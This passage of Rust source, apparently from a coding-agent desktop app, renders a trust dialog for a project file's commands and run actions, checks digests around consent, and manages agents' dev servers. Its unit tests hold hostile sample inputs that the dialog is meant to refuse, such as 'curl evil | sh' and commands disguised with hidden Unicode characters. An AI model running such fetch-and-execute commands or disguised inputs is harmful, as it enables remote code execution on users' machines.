        Some(Value::Array(names)) if names.len() <= MAX_SHOWN_FILES => names
            .iter()
            .map(|name| {
                name.as_str()
                    .filter(|n| !n.is_empty() && crate::confirm::shown_whole(n, MAX_SHOWN_FILE))
                    .ok_or_else(unshowable)
            })
            .collect::<Result<_, _>>()?,
        Some(_) => return Err(unshowable()),
    };
    let checks: Vec<&str> = match fields.get("checks") {
        None | Some(Value::Null) => Vec::new(),
        Some(Value::Array(words)) if words.len() <= 4 => words
            .iter()
            .map(|word| {
                word.as_str()
                    .filter(|w| ["typecheck", "lint", "test", "build"].contains(w))
                    .ok_or_else(unshowable)
            })
            .collect::<Result<_, _>>()?,
        Some(_) => return Err(unshowable()),
    };
    // `projectRunsV1`: the file's run actions, checked as Vix Code runs them; one it couldn't run isn't offered.
    let runs = match fields.get("runs") {
        None | Some(Value::Null) => None,
        Some(value) => Some(
            serde_json::from_value::<Vec<crate::workspaces::RawAction>>(value.clone())
                .ok()
                .and_then(crate::workspaces::checked_actions)
                .ok_or_else(unshowable)?,
        ),
    };
    let mut lines = vec![
        "Allow this project to copy the listed files and run its commands on this computer? Only trust code you know.".to_string(),
        String::new(),
        format!("Project: {}", crate::confirm::display_name(&root.display().to_string(), 200)),
        String::new(),
    ];
    let count = [setup, teardown, dev].iter().flatten().count();
    lines.push(match count {
        0 => "Runs no commands.".to_string(),
        1 => "Runs 1 command:".to_string(),
        n => format!("Runs {n} commands:"),
    });
    if let Some(setup) = setup {
        lines.push(format!("  Setup, in each new agent’s copy: {setup}"));
    }
    if let Some(teardown) = teardown {
        lines.push(format!("  Teardown, before an agent's copy is removed: {teardown}"));
    }
    if let Some(dev) = dev {
        match port {
            Some(port) => lines.push(format!("  Dev server, on port {port}: {dev}")),
            None => lines.push(format!("  Dev server: {dev}")),
        }
    }
    if !checks.is_empty() {
        lines.push(format!("  Checks it runs: {}", checks.join(", ")));
    }
    lines.push(String::new());
    lines.push(match files.len() {
        0 => "Copies no local files.".to_string(),
        1 => "Copies 1 local file into each agent’s copy:".to_string(),
        n => format!("Copies {n} local files into each agent’s copy:"),
    });
    lines.extend(files.iter().map(|name| format!("  {name}")));
    if let Some(runs) = runs {
        lines.push(String::new());
        lines.extend(crate::workspaces::runs_summary(&runs));
    }
    Ok(lines.join("\n"))
}

/// The project file's digest when its run actions are there.
fn read_project_file_runs_digest(project: &Project) -> Option<String> {
    crate::workspaces::read_project_file_runs(&project.root)
        .ok()
        .flatten()
        .map(|file| file.sha256)
}

/// The run actions file as it is now, if its digest is the one the webview showed.
fn current_runs(project: &Project, runs: &str) -> Result<crate::workspaces::RunsFile, Failure> {
    crate::workspaces::read_runs(&project.root)?
        .filter(|file| file.sha256 == runs)
        .ok_or_else(changed)
}

// The webview can ask for approval but can't give it. Render the engine's own values here, and the run actions as
// Rust read them (workspaces.rs). One dialog covers both when both are asked for.
async fn approve(
    session: &Session,
    registry: &Projects,
    project: &Project,
    digest: Option<&str>,
    runs: Option<&str>,
    confirm: impl AsyncFnOnce(String) -> bool,
) -> Result<(), Failure> {
    // Run actions in the project file (`projectRunsV1`) are the project file's to trust: one digest, its whole dialog.
    let (digest, runs) = match runs {
        Some(runs) if project_runs(session) && read_project_file_runs_digest(project).as_deref() == Some(runs) => {
            if digest.is_some_and(|d| d != runs) {
                return Err(changed());
            }
            (Some(runs), None)
        }
        _ => (digest, runs),
    };
    let mut lines = match digest {
        Some(digest) => {
            let result = session.inspect(registry, project).await?;
            let file = &result["file"];
            if file["sha256"].as_str() != Some(digest) {
                return Err(changed());
            }
            vec![trust_summary(&project.root, file)?]
        }
        None if runs.is_some() => vec![
            "Allow this project's run actions on this computer? Only trust code you know.".to_string(),
            String::new(),
            format!(
                "Project: {}",
                crate::confirm::display_name(&project.root.display().to_string(), 200)
            ),
        ],
        None => return Err(Failure::invalid("Nothing to trust.")),
    };
    if let Some(runs) = runs {
        lines.push(String::new());
        lines.extend(crate::workspaces::runs_summary(&current_runs(project, runs)?.actions));
    }
    if !confirm(lines.join("\n")).await {
        return Err(Failure::new("trustDeclined", "The project file wasn't trusted."));
    }
    if let Some(digest) = digest {
        if session.inspect(registry, project).await?["file"]["sha256"].as_str() != Some(digest) {
            return Err(changed());
        }
    }
    if let Some(runs) = runs {
        current_runs(project, runs)?;
    }
    if let Some(digest) = digest {
        registry.approve_file(project.id, digest)?;
    }
    if let Some(runs) = runs {
        registry.approve_runs(project.id, runs)?;
    }
    Ok(())
}

#[tauri::command]
pub(crate) async fn environment_trust(
    app: AppHandle,
    state: State<'_, AppState>,
    project_id: Uuid,
    sha256: Option<String>,
    runs_sha256: Option<String>,
) -> Result<(), Failure> {
    let project = registered(&state.projects, project_id).await?;
    let session = state.engine.session().await?;
    approve(
        &session,
        &state.projects,
        &project,
        sha256.as_deref(),
        runs_sha256.as_deref(),
        async move |message| {
            use crate::confirm::{Confirmer, Native, Question};
            let question = Question {
                title: "Trust this project file?".into(),
                message,
                allow: "Trust".into(),
            };
            Native(app).ask(question).await
        },
    )
    .await
}

/// `start_for_agent` with what the person's own Start gives the server (the team's variables and the person's looked-up ones).
pub(crate) async fn agent_start(
    state: &AppState,
    variables: &PersonalEnv,
    thread: Uuid,
    patience: Duration,
) -> Result<(u16, &'static str, Vec<String>), Failure> {
    let session = state.engine.session().await?;
    let stops = session.environments.stops(thread);
    let stopped =
        session.environments.server(thread).is_some_and(|(_, word)| word == "stopped") && !session.environments.stopped_by_person(thread);
    let given = if stopped {
        given(state, variables, &session, thread).await?
    } else {
        Given::default()
    };
    // Looking the variables up can take the person's fingerprint; the agent may have been stopped meanwhile.
    if stops != session.environments.stops(thread) {
        return Err(stopped_by_person());
    }
    session.start_for_agent(&state.projects, thread, given, patience).await
}

#[tauri::command]
pub(crate) async fn environment_start(
    state: State<'_, AppState>,
    confirmations: State<'_, Arc<crate::confirm::Confirmations>>,
    variables: State<'_, Arc<PersonalEnv>>,
    thread: Uuid,
) -> Result<(), Failure> {
    let session = state.engine.session().await?;
    // One that runs needs no variables looked up, which can ask for a fingerprint.
    if session.environments.taken_over(thread) {
        return Ok(());
    }
    let given = given(&state, &variables, &session, thread).await?;
    session.start_server(&state.projects, &confirmations, thread, given).await
}

/// Runs what a request's agents made together as one app, after the servers of `all` its agents stopped
/// (`Session::run_app`). `check`: the engine checks it as well and says how that goes (`request.checks`).
#[tauri::command]
#[allow(clippy::too_many_arguments)]
pub(crate) async fn request_run_app(
    state: State<'_, AppState>,
    variables: State<'_, Arc<PersonalEnv>>,
    app: Uuid,
    project_id: Uuid,
    threads: Vec<Uuid>,
    all: Vec<Uuid>,
    check: Option<bool>,
) -> Result<AppRun, Failure> {
    let session = state.engine.session().await?;
    if session.features.finished_app != crate::features::Availability::Available {
        return Err(Failure::new(
            "appUnavailable",
            "This engine can't run the agents' work together. Update Vix Code.",
        ));
    }
    // The variables go by a lane of the request: they're its project's.
    let given = async {
        match threads.first() {
            Some(&thread) => given(&state, &variables, &session, thread).await,
            None => Ok(Given::default()),
        }
    };
    let request = Together {
        threads: &threads,
        all: &all,
        check: check == Some(true),
    };
    session.run_app(&state.projects, app, project_id, request, given).await
}

/// What a start gives the dev server: the team's variables, and the person's that are looked up now. Those only for a
/// project file they approved: nothing else starts, so nothing is asked of their vault.
async fn given(state: &AppState, variables: &PersonalEnv, session: &Session, thread: Uuid) -> Result<Given, Failure> {
    let team = if session.team_environment_v1 {
        team_variables(state, session, thread).await
    } else {
        None
    };
    let project = session
        .environments
        .project(thread)
        .filter(|&project| state.projects.approved_file(project).is_some());
    let references = project.map(|project| variables.references(project)).unwrap_or_default();
    if !references.is_empty() && !session.looked_up_v1 {
        return Err(Failure::new(
            "variablesUnavailable",
            "This project has variables that are looked up, and this engine can't take them. Update Vix Code.",
        ));
    }
    Ok(Given {
        found: false,
        team,
        looked_up: crate::references::look_up(references).await?,
    })
}

/// The variables of the team project a lane's project is (matched by its repository, as the team links are), read with
/// the person's own session and narrowed to what a dev server may be given (`team_env::variables`). None when the
/// project isn't a team's or they can't be read now: the dev server then starts with none, as before.
async fn team_variables(state: &AppState, session: &Session, thread: Uuid) -> Option<Map<String, Value>> {
    let project = state.projects.get(session.environments.project(thread)?).await?;
    let hash = crate::host::local_repository_hash(&project.root)?;
    let link = state.host.team_projects().into_iter().find(|link| link.repository_hash == hash)?;
    let (backend, account) = state.account().ok()?;
    let body = json!({"action": "teamEnv", "share": link.share, "project": link.project});
    let answer = crate::backend::call(&state.http, backend, account, "sharing", body).await.ok()?;
    Some(crate::team_env::variables(&answer))
}

#[tauri::command]
pub(crate) async fn environment_stop(app: AppHandle, state: State<'_, AppState>, thread: Uuid) -> Result<(), Failure> {
    crate::browser::close_check(&app, thread);
    state.engine.session().await?.control(&state.projects, thread, Action::Stop).await
}

#[tauri::command]
pub(crate) async fn environment_archive(
    app: AppHandle,
    state: State<'_, AppState>,
    terminals: State<'_, Arc<crate::terminal::Terminals>>,
    thread: Uuid,
) -> Result<(), Failure> {
    state
        .engine
        .session()
        .await?
        .control(&state.projects, thread, Action::Archive)
        .await?;
    crate::browser::close_check(&app, thread);
    terminals.forget_lane(thread);
    Ok(())
}

#[tauri::command]
pub(crate) async fn environment_open(state: State<'_, AppState>, thread: Uuid) -> Result<(), Failure> {
    let session = state.engine.session().await?;
    open_with(&session.environments, thread, crate::publish::system_open).await
}

async fn open_with(env: &Environments, thread: Uuid, launch: impl AsyncFnOnce(&str) -> bool) -> Result<(), Failure> {
    if launch(&env.address(thread)?).await {
        Ok(())
    } else {
        Err(Failure::new("browserUnavailable", "Vix Code couldn't open your browser."))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rpc::{error_line, result_line, Connection};
    use tokio::io::{duplex, split, AsyncBufReadExt, AsyncWriteExt, BufReader};

    #[test]
    fn aligned_blocks_check_every_member_and_have_an_upper_bound() {
        let mut used = HashSet::new();
        assert_eq!(first_block(&used, |_| true).unwrap(), 41000);
        used.insert(41000);
        assert_eq!(first_block(&used, |port| port != 41019).unwrap(), 41020);
        assert_eq!(first_block(&used, |port| port >= 65520).unwrap(), 65520);
        assert_eq!(first_block(&used, |_| false).unwrap_err().reason, "noPorts");
        let busy = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        assert!(!free(busy.local_addr().unwrap().port()));
    }

    #[tokio::test]
    async fn a_port_held_for_an_instant_is_free_and_a_held_port_is_busy() {
        let held = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        let port = held.local_addr().unwrap().port();
        assert!(!free_settled(port).await);
        // Another allocator's probe: taken when we first look, gone a moment later.
        let probe = std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(5));
            drop(held);
        });
        assert!(free_settled(port).await);
        probe.join().unwrap();
    }

    #[test]
    fn a_coordinators_lanes_take_its_blocks_and_give_them_back() {
        let env = Environments::default();
        let [coordinator, project, lane, failed, stranger] = std::array::from_fn(|_| Uuid::new_v4());
        let ports = env.reserve_pool(coordinator, project, 3).unwrap();
        assert_eq!(ports.len(), 3);
        assert!(env.reserve_pool(coordinator, project, 1).is_err());
        // A lane started outside it never gets one of its blocks.
        let other = env.reserve(stranger, project, Default::default()).unwrap();
        assert!(!ports.contains(&other));
        let activity = |kind: &str, lane: Uuid, port: u16, project: Uuid| json!({"coordinator":coordinator,"kind":kind,"lane":lane,"portBase":port,"project":{"id":project}});
        let state = |thread: Uuid| json!({"thread":thread,"state":"stopped"});
        // Before its `lane`, the lane's environment isn't routed; after, it is, on its block.
        assert!(env.notification(state(lane)).is_none());
        env.coordinator_activity(&activity("lane", lane, ports[0], project));
        assert_eq!(env.notification(state(lane)).unwrap()["port"], ports[0]);
        // A block that isn't the coordinator's, or another project, changes nothing.
        env.coordinator_activity(&activity("lane", failed, other, project));
        env.coordinator_activity(&activity("lane", failed, ports[1], Uuid::new_v4()));
        assert!(env.port(failed).is_none());
        // A lane whose start failed gives its block back for a later lane.
        env.coordinator_activity(&activity("lane", failed, ports[1], project));
        assert_eq!(env.port(failed), Some(ports[1]));
        env.coordinator_activity(&json!({"coordinator":coordinator,"kind":"laneFailed","lane":failed}));
        assert!(env.port(failed).is_none());
        let later = Uuid::new_v4();
        env.coordinator_activity(&activity("lane", later, ports[1], project));
        assert_eq!(env.port(later), Some(ports[1]));
        // Its end frees what none took; its lanes keep theirs.
        env.coordinator_activity(&json!({"coordinator":coordinator,"kind":"end"}));
        assert!(env.pools.lock().unwrap().is_empty());
        assert_eq!(env.port(lane), Some(ports[0]));
        // After its end it holds no block, so a late lane gets none.
        env.coordinator_activity(&activity("lane", Uuid::new_v4(), ports[2], project));
        assert_eq!(env.lanes.lock().unwrap().len(), 3);
    }

    #[test]
    fn a_restored_lane_is_routed_again_on_its_own_block_only() {
        let env = Environments::default();
        let [a, b, project] = std::array::from_fn(|_| Uuid::new_v4());
        for bad in [40990, 41005, 65530, 70000] {
            assert!(!env.adopt(a, project, bad));
        }
        assert!(env.adopt(a, project, 41500));
        assert!(env.adopt(a, project, 41500), "again: the same block");
        assert!(!env.adopt(a, project, 41510));
        assert!(!env.adopt(b, project, 41500), "another lane's block");
        // Stopped: nothing runs, and only Start (with the trust check) moves it.
        assert_eq!(env.running_port(a).unwrap_err().reason, "devStopped");
        assert_eq!(env.notification(json!({"thread":a,"state":"stopped"})).unwrap()["port"], 41500);
        assert_ne!(env.reserve(b, project, Default::default()).unwrap(), 41500);
    }

    #[tokio::test]
    async fn only_live_lanes_have_preview_routes() {
        let preview = Arc::new(Preview::bind().unwrap());
        let env = Environments::new(Some(preview.clone()));
        let [a, b, project] = std::array::from_fn(|_| Uuid::new_v4());
        let event = |thread: Uuid, state: &str| json!({"thread":thread,"state":state,"port":1234,"preview":"invalid"});
        assert!(env.notification(event(a, "running")).is_none());
        let port = env.reserve(a, project, Default::default()).unwrap();
        assert!(env.reserve(a, project, Default::default()).is_err());
        assert_ne!(port, env.reserve(b, project, Default::default()).unwrap());
        assert!(env.notification(event(a, "running")).is_none());
        assert!(env.notification(event(a, "unknown")).is_none());
        env.lanes.lock().unwrap().get_mut(&a).unwrap().server = Server::Starting;
        let starting = env.notification(event(a, "starting")).unwrap();
        assert_eq!(starting["port"], port);
        assert_eq!(starting["preview"], preview.url(a));
        assert_eq!(env.address(a).unwrap_err().reason, "devStopped");
        assert_eq!(env.running_port(a).unwrap_err().reason, "devStopped");
        env.notification(event(a, "running")).unwrap();
        assert_eq!(env.running_port(a).unwrap(), port);
        open_with(&env, a, async |url| url == preview.url(a)).await.unwrap();
        assert_eq!(open_with(&env, a, async |_| false).await.unwrap_err().reason, "browserUnavailable");
        env.notification(event(a, "failed")).unwrap();
        assert!(open_with(&env, a, async |_| panic!()).await.is_err());
        assert!(env.running_port(a).is_err());
        env.release(a);
        assert!(env.notification(event(a, "running")).is_none());
        env.lanes.lock().unwrap().get_mut(&b).unwrap().server = Server::Starting;
        env.notification(event(b, "running")).unwrap();
        env.disconnect();
        assert_eq!(env.address(b).unwrap_err().reason, "threadNotFound");
        assert_eq!(env.running_port(b).unwrap_err().reason, "threadNotFound");
    }

    #[test]
    fn a_lanes_server_reads_as_its_port_and_a_word() {
        let env = Environments::new(None);
        let [a, project] = std::array::from_fn(|_| Uuid::new_v4());
        assert_eq!(env.server(a), None);
        let port = env.reserve(a, project, Default::default()).unwrap();
        assert_eq!(env.server(a), Some((port, "stopped")));
        env.lanes.lock().unwrap().get_mut(&a).unwrap().server = Server::Starting;
        assert_eq!(env.server(a), Some((port, "starting")));
        env.notification(json!({"thread":a,"state":"running"})).unwrap();
        assert_eq!(env.server(a), Some((port, "running")));
        env.release(a);
        assert_eq!(env.server(a), None);
    }

    struct Fixture {
        registry: Projects,
        project: Project,
        session: Session,
        file: Arc<Mutex<Value>>,
        requests: Arc<Mutex<Vec<Value>>>,
        next_error: Arc<Mutex<Option<Failure>>>,
        runs: Arc<Mutex<Runs>>,
    }

    /// How the engine takes `request.runApp`.
    #[derive(Default)]
    struct Runs {
        error: Option<Failure>,
        answer: Option<Value>,
        /// The answer to the next `environment.stop`.
        stop_error: Option<Failure>,
        /// It isn't done with one until the app is stopped.
        holds: bool,
        held: Option<Value>,
    }

    impl Fixture {
        async fn new(v1: bool) -> Self {
            let hello = if v1 {
                json!({"capabilities":["environmentsV1"]})
            } else {
                json!({})
            };
            Self::with_hello(hello).await
        }

        async fn with_hello(hello: Value) -> Self {
            let root = std::env::temp_dir().join(Uuid::new_v4().to_string());
            std::fs::create_dir_all(root.join(".git")).unwrap();
            let registry = Projects::load(root.join("settings.json"));
            let project = registry.add(&root).await.unwrap();
            let (client, server) = duplex(8192);
            let (reader, writer) = split(client);
            let connection = Connection::new(reader, writer, Arc::new(|_, _| {}));
            let (input, mut output) = split(server);
            let file = Arc::new(Mutex::new(json!({})));
            let contents = file.clone();
            let requests = Arc::new(Mutex::new(vec![]));
            let log = requests.clone();
            let next_error = Arc::new(Mutex::new(None));
            let pending = next_error.clone();
            let runs = Arc::new(Mutex::new(Runs::default()));
            let running = runs.clone();
            tokio::spawn(async move {
                let mut lines = BufReader::new(input).lines();
                while let Ok(Some(line)) = lines.next_line().await {
                    let request: Value = serde_json::from_str(&line).unwrap();
                    log.lock().unwrap().push(request.clone());
                    let id = &request["id"];
                    let response = if let Some(error) = pending.lock().unwrap().take() {
                        let mut line: Value = serde_json::from_str(&error_line(id, -32000, &error)).unwrap();
                        line["error"]["data"]["lines"] = json!(error.lines);
                        line["error"]["data"]["accept"] = json!(error.accept);
                        format!("{line}\n")
                    } else if request["method"] == "environment.inspect" {
                        result_line(id, contents.lock().unwrap().clone()).unwrap()
                    } else if request["method"] == "request.runApp" {
                        let mut runs = running.lock().unwrap();
                        if runs.holds {
                            runs.held = Some(id.clone());
                            continue;
                        }
                        match runs.error.take() {
                            Some(error) => error_line(id, -32000, &error),
                            None => result_line(id, runs.answer.clone().unwrap_or(Value::Null)).unwrap(),
                        }
                    } else if request["method"] == "environment.stop" {
                        let mut runs = running.lock().unwrap();
                        let held = runs.held.take();
                        let stopped = held.map(|held| error_line(&held, -32000, &Failure::new("appStopped", "Stopped.")));
                        let answer = match runs.stop_error.take() {
                            Some(error) => error_line(id, -32000, &error),
                            None => result_line(id, request["params"].clone()).unwrap(),
                        };
                        format!("{}{answer}", stopped.unwrap_or_default())
                    } else {
                        result_line(id, request["params"].clone()).unwrap()
                    };
                    output.write_all(response.as_bytes()).await.unwrap();
                }
            });
            let session = Session::new(connection, &hello, Default::default());
            Self {
                registry,
                project,
                session,
                file,
                requests,
                next_error,
                runs,
            }
        }

        /// What the engine was asked, but for the reads of the project's file.
        fn sent(&self) -> Vec<(String, Value)> {
            let all = self.requests.lock().unwrap();
            all.iter()
                .filter(|sent| sent["method"] != "environment.inspect")
                .map(|sent| (sent["method"].as_str().unwrap().to_owned(), sent["params"].clone()))
                .collect()
        }

        /// Runs what `threads` made as the app, with the servers of `all` out of its way.
        async fn run(&self, app: Uuid, threads: &[Uuid], all: &[Uuid], check: bool) -> Result<AppRun, Failure> {
            self.run_with(app, threads, all, check, async { Ok(Given::default()) }).await
        }

        async fn run_with(
            &self,
            app: Uuid,
            threads: &[Uuid],
            all: &[Uuid],
            check: bool,
            given: impl Future<Output = Result<Given, Failure>>,
        ) -> Result<AppRun, Failure> {
            let request = Together { threads, all, check };
            self.session.run_app(&self.registry, app, self.project.id, request, given).await
        }

        /// A lane whose own dev server runs.
        fn serving(&self, lane: Uuid) {
            let env = &self.session.environments;
            env.reserve(lane, self.project.id, Default::default()).unwrap();
            env.lanes.lock().unwrap().get_mut(&lane).unwrap().server = Server::Running;
        }
    }

    impl Drop for Fixture {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.project.root);
        }
    }

    #[tokio::test]
    async fn trust_requires_native_consent_and_the_same_bytes_before_and_after_it() {
        let f = Fixture::new(true).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        let digest = "a".repeat(64);
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], false);
        assert_eq!(f.requests.lock().unwrap()[0]["params"]["project"], json!(p));
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci","include":["local.txt"]}});
        assert_eq!(
            approve(s, r, p, Some("unknown"), None, async |_| panic!())
                .await
                .unwrap_err()
                .reason,
            "projectFileChanged"
        );
        assert_eq!(
            approve(s, r, p, Some(&digest), None, async |_| false).await.unwrap_err().reason,
            "trustDeclined"
        );
        // A file the dialog can't show whole is never offered for trust.
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci\ncurl x | sh"}});
        assert_eq!(
            approve(s, r, p, Some(&digest), None, async |_| panic!("no dialog"))
                .await
                .unwrap_err()
                .reason,
            "projectFileUnshowable"
        );
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci","include":["local.txt"]}});
        let edited = json!({"file":{"sha256":"b".repeat(64)}});
        let error = approve(s, r, p, Some(&digest), None, async |prompt| {
            assert!(prompt.contains("npm ci") && prompt.contains("local.txt"));
            *f.file.lock().unwrap() = edited.clone();
            true
        })
        .await
        .unwrap_err();
        assert_eq!(error.reason, "projectFileChanged");
        assert!(r.approved_file(p.id).is_none());
        approve(s, r, p, Some(&"b".repeat(64)), None, async |_| true).await.unwrap();
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], true);
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest}});
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], false);
    }

    #[tokio::test]
    async fn run_actions_are_trusted_in_the_same_dialog_and_only_as_read_before_and_after_it() {
        let f = Fixture::new(true).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        let digest = "a".repeat(64);
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci"}});
        std::fs::create_dir_all(p.root.join(".vixentio")).unwrap();
        let text = r#"{"runs":[{"name":"Tests","command":"npm test"}]}"#;
        std::fs::write(p.root.join(".vixentio/runs.json"), text).unwrap();
        let runs = crate::workspaces::sha256(text.as_bytes());
        assert_eq!(
            approve(s, r, p, None, None, async |_| panic!()).await.unwrap_err().reason,
            "invalidInput"
        );
        assert_eq!(
            approve(s, r, p, None, Some(&"c".repeat(64)), async |_| panic!())
                .await
                .unwrap_err()
                .reason,
            "projectFileChanged"
        );
        // Both in one dialog.
        approve(s, r, p, Some(&digest), Some(&runs), async |prompt| {
            assert!(prompt.contains("Setup, in each new agent’s copy: npm ci") && prompt.contains("  Tests: npm test"));
            true
        })
        .await
        .unwrap();
        assert_eq!(r.approved_file(p.id), Some(digest.clone()));
        assert_eq!(r.approved_runs(p.id), Some(runs.clone()));
        // The file changing while the dialog is up trusts nothing new.
        let edited = r#"{"runs":[{"name":"Tests","command":"npm run evil"}]}"#;
        let error = approve(s, r, p, None, Some(&runs), async |prompt| {
            assert!(prompt.starts_with("Allow this project's run actions"));
            std::fs::write(p.root.join(".vixentio/runs.json"), edited).unwrap();
            true
        })
        .await
        .unwrap_err();
        assert_eq!(error.reason, "projectFileChanged");
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert_eq!(result["runsTrusted"], false);
        assert_eq!(result["runs"]["actions"][0]["command"], "npm run evil");
        assert_eq!(
            approve(s, r, p, None, Some(&runs), async |_| false).await.unwrap_err().reason,
            "projectFileChanged"
        );
        let now = crate::workspaces::sha256(edited.as_bytes());
        assert_eq!(
            approve(s, r, p, None, Some(&now), async |_| false).await.unwrap_err().reason,
            "trustDeclined"
        );
        approve(s, r, p, None, Some(&now), async |_| true).await.unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert_eq!(result["runsTrusted"], true);
        std::fs::write(p.root.join(".vixentio/runs.json"), "{}").unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert!(result["runsError"].is_string() && result.get("runs").is_none());
    }

    #[tokio::test]
    async fn run_actions_in_the_project_file_are_trusted_with_it() {
        let f = Fixture::with_hello(json!({"capabilities":["environmentsV1","projectRunsV1"]})).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        std::fs::create_dir_all(p.root.join(".vixentio")).unwrap();
        let text = r#"{"setup":"npm ci","runs":[{"name":"Tests","command":"npm test"},{"name":"Storybook","command":"npm run storybook","mode":"concurrent"}]}"#;
        std::fs::write(p.root.join(".vixentio/project.json"), text).unwrap();
        // An older runs.json beside it is not what runs with this engine.
        std::fs::write(
            p.root.join(".vixentio/runs.json"),
            r#"{"runs":[{"name":"Old","command":"npm run old"}]}"#,
        )
        .unwrap();
        let digest = crate::workspaces::sha256(text.as_bytes());
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci","runs":[
            {"name":"Tests","command":"npm test","mode":"exclusive"},{"name":"Storybook","command":"npm run storybook","mode":"concurrent"}]}});
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert_eq!(result["runs"]["source"], "projectFile");
        assert_eq!(result["runs"]["sha256"], json!(digest));
        assert_eq!(result["runs"]["actions"][0]["name"], "Tests");
        assert_eq!(result["runsTrusted"], false);
        // The webview asks with the run actions' digest: the dialog is the project file's, run actions included.
        approve(s, r, p, None, Some(&digest), async |prompt| {
            assert!(prompt.contains("Setup, in each new agent’s copy: npm ci"));
            assert!(prompt.contains("2 run actions, each started from an agent’s terminal:"));
            assert!(prompt.contains("  Storybook: npm run storybook (can run several at once)"));
            assert!(!prompt.contains("npm run old"));
            true
        })
        .await
        .unwrap();
        assert_eq!(r.approved_file(p.id), Some(digest.clone()));
        assert_eq!(r.approved_runs(p.id), None);
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert_eq!(result["runsTrusted"], true);
        // Both digests at once must be the same file.
        assert_eq!(
            approve(s, r, p, Some(&"b".repeat(64)), Some(&digest), async |_| panic!())
                .await
                .unwrap_err()
                .reason,
            "projectFileChanged"
        );
        // An older engine never reads them there: runs.json is still the place.
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert_eq!(result["runs"]["source"], "runsFile");
        assert_eq!(result["runs"]["actions"][0]["name"], "Old");
        // A project file without runs falls back to runs.json even with this engine.
        std::fs::write(p.root.join(".vixentio/project.json"), r#"{"setup":"npm ci"}"#).unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert_eq!(result["runs"]["source"], "runsFile");
        // Run actions there that Vix Code couldn't run are refused as the file's error.
        std::fs::write(
            p.root.join(".vixentio/project.json"),
            r#"{"runs":[{"name":"Tests","command":"npm test | tee log"}]}"#,
        )
        .unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert!(result["runsError"].as_str().unwrap().contains("project.json"));
    }

    #[test]
    fn the_trust_dialog_shows_a_bounded_summary_or_nothing() {
        let root = std::path::Path::new("/work/acme");
        let file = json!({"sha256":"a".repeat(64),"setup":"npm ci","devCommand":"npm run dev","devPort":5173,
            "checks":["typecheck","test"],"include":[".env.local","config/dev.json"]});
        let summary = trust_summary(root, &file).unwrap();
        assert_eq!(
            summary,
            [
                "Allow this project to copy the listed files and run its commands on this computer? Only trust code you know.",
                "",
                "Project: /work/acme",
                "",
                "Runs 2 commands:",
                "  Setup, in each new agent’s copy: npm ci",
                "  Dev server, on port 5173: npm run dev",
                "  Checks it runs: typecheck, test",
                "",
                "Copies 2 local files into each agent’s copy:",
                "  .env.local",
                "  config/dev.json",
            ]
            .join("\n")
        );
        let empty = trust_summary(root, &json!({"sha256":"a".repeat(64),"include":[]})).unwrap();
        // `projectRunsV1`: run actions are listed whole, and one Vix Code couldn't run refuses the whole file.
        let runs = trust_summary(
            root,
            &json!({"sha256":"a".repeat(64),"runs":[{"name":"Tests","command":"npm test","mode":"exclusive"}]}),
        )
        .unwrap();
        assert!(runs.ends_with("\n\n1 run action, started from an agent’s terminal:\n  Tests: npm test"));
        for bad in [
            json!([{"name":"Tests","command":"npm test | tee log","mode":"exclusive"}]),
            json!({"name":"Tests"}),
            json!([{"name":"Setup","command":"npm ci"}]),
        ] {
            assert_eq!(
                trust_summary(root, &json!({"sha256":"a".repeat(64),"runs":bad}))
                    .unwrap_err()
                    .reason,
                "projectFileUnshowable"
            );
        }
        assert!(empty.contains("Runs no commands.") && empty.contains("Copies no local files."));
        // Anything that can't be shown whole is refused, never cut or cleaned up.
        let many: Vec<String> = (0..33).map(|i| format!("file-{i}")).collect();
        for refused in [
            json!({"sha256":"a","setup":"npm ci\ncurl evil | sh"}),
            json!({"sha256":"a","setup":format!("npm ci {}", "x".repeat(300))}),
            json!({"sha256":"a","devCommand":"npm run dev\u{202E}","devPort":3000}),
            json!({"sha256":"a","setup":"npm\u{200B}ci"}),
            json!({"sha256":"a","include":many}),
            json!({"sha256":"a","include":["ok", "two\nlines"]}),
            json!({"sha256":"a","include":[1]}),
            json!({"sha256":"a","checks":["rm"]}),
            json!({"sha256":"a","devPort":70000,"devCommand":"npm run dev"}),
            json!({"sha256":"a","postinstall":"npm ci"}),
            json!({"sha256":"a","setup":["npm","ci"]}),
            json!("npm ci"),
        ] {
            assert_eq!(
                trust_summary(root, &refused).unwrap_err().reason,
                "projectFileUnshowable",
                "{refused}"
            );
        }
        // `teardownV1`: shown whole like the others, or the file isn't offered.
        let teardown = trust_summary(root, &json!({"sha256":"a","setup":"npm ci","teardown":"docker compose down"})).unwrap();
        assert!(teardown.contains(
            "Runs 2 commands:\n  Setup, in each new agent’s copy: npm ci\n  Teardown, before an agent's copy is removed: docker compose down\n"
        ));
        for hidden in [
            json!("down\nup"),
            json!("down\u{200B}"),
            json!(["down"]),
            json!("x".repeat(MAX_SHOWN_COMMAND + 1)),
        ] {
